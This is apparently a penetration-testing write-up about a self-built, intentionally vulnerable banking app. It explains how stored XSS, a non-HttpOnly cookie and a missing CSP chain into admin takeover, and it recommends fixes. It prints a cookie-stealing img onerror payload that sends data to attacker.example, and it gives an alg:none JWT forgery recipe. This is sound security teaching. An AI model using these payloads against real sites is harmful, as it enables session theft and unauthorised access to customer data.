# How one support ticket can take over a bank's admin account

*A walkthrough of the most interesting bug I found while pentesting my own
intentionally-vulnerable web app — and why "just one XSS" is rarely just one XSS.*

---

I built a small mock banking app called **Finwise** specifically so I could break it,
then wrote up the results as a professional penetration-test report. Finwise is riddled
with deliberate OWASP Top 10 flaws, but the finding I keep coming back to isn't the
flashiest single bug — it's the **chain**. It shows how a handful of "medium" problems
line up into a full administrator account takeover that an attacker can trigger with
nothing more than a customer account and a support ticket.

Here's the whole thing, start to finish.

## The setup

Finwise is a normal-looking neobank. Customers log in, see a balance, send money, and
can message support. Staff read those messages in a back-office inbox at
`/admin/support`. Totally mundane — which is exactly why it's dangerous.

Three design decisions, each defensible-sounding on its own, combine badly:

1. **Support messages are rendered without output encoding.** A developer wanted to
   allow a bit of formatting and reached for the template engine's "raw HTML" escape
   hatch.
2. **The session token lives in a cookie that isn't marked `HttpOnly`.** The
   single-page frontend wanted to read it from JavaScript, so the flag got dropped.
3. **There's no Content-Security-Policy.** Nobody added one.

Individually: a code-review nit, a config choice, a missing header. Together: game over.

## Step 1 — Plant the payload

I log in as a low-privileged user (I registered one in about five seconds — Finwise has
no approval step and no password policy, which is its own finding). Then I open the
support form and submit a message whose body is:

```html
<img src=x onerror="fetch('https://attacker.example/c?'+document.cookie)">
```

That's it. No exotic payload — an image tag with a broken `src`, so the `onerror`
handler fires. The message is stored verbatim in the database.

## Step 2 — Let the victim come to me

This is the part I like. I don't have to phish anyone or guess a password. I just
**wait**. Sometime later an administrator does their job and opens the support inbox.
The stored `<img>` renders, `onerror` executes **in the admin's browser, in the
Finwise origin**, and because the session cookie isn't `HttpOnly`, `document.cookie`
hands my script the admin's `session_token`. The `fetch()` ships it to my server.

If a CSP had been in place, the inline handler and the outbound request would likely
have been blocked. There wasn't one.

## Step 3 — Become admin

I take the stolen token, drop it into my own browser (or Burp Repeater), and reload
`/admin`. The entire customer table loads for me: names, emails, **Social Security
numbers**, balances. I'm now operating as the administrator. Using the same access I
can hit the IDOR-prone APIs (`/api/account/<id>`) and walk every account in the
database.

Total attacker cost: one throwaway account and one message. No malware, no password
cracking, no social engineering.

## The uncomfortable shortcut

While documenting this, I realised the chain above is actually the *polite* way in.
Finwise verifies its JSON Web Tokens with a hand-rolled function that trusts the `alg`
field in the token header. Set `alg` to `none` and it skips signature verification
entirely. So I can forge an admin token offline — no victim, no waiting, no secret:

```
header  = base64url({"alg":"none","typ":"JWT"})
payload = base64url({"uid":99,"username":"attacker","role":"admin"})
token   = header + "." + payload + "."      # empty signature
```

Send that as the `session_token` cookie and `/admin` opens right up. (And even if
`none` were blocked, the signing secret is `s3cr3t` — a wordlist entry a cracker
recovers in under a second.)

Finding **multiple independent paths to full compromise** is what pushed the overall
risk rating to Critical. Defenders have to close all of them; an attacker only needs
one.

## Why this matters

It's tempting to triage a stored XSS as "medium — needs user interaction." But impact
isn't a property of a single bug; it's a property of the system. Here, "medium" XSS
plus a missing cookie flag plus a missing header equals administrator takeover and a
reportable PII breach. The CVSS score of the XSS alone undersells the real-world
outcome, which is why the report documents the chain explicitly rather than leaving the
reader to connect the dots.

## The fixes (all boring, all cheap)

- **Encode output on render.** Don't bypass the template engine's auto-escaping. If
  rich text is genuinely required, run it through a vetted sanitiser.
- **Set `HttpOnly`, `Secure`, `SameSite` on session cookies** so script can't read
  them. If the frontend needs to read session state, redesign that — don't expose the
  token.
- **Add a strict Content-Security-Policy** as defence-in-depth; it would have broken
  both the inline handler and the exfiltration request.
- **Stop trusting the token's `alg`.** Use a real JWT library, pin the algorithm to an
  allow-list, and load a long random secret from a secrets manager.

None of these are expensive or clever. That's the lesson I took away: most
catastrophic web compromises aren't one brilliant exploit — they're three mundane
oversights that nobody connected. The pentester's job is to connect them before someone
else does.

---

*Finwise is a purpose-built lab app I test against locally, with authorisation, on
systems I own. Never run these techniques against systems you don't have explicit
permission to test. Full report, CVSS scoring and remediation code are in the
accompanying write-up.*
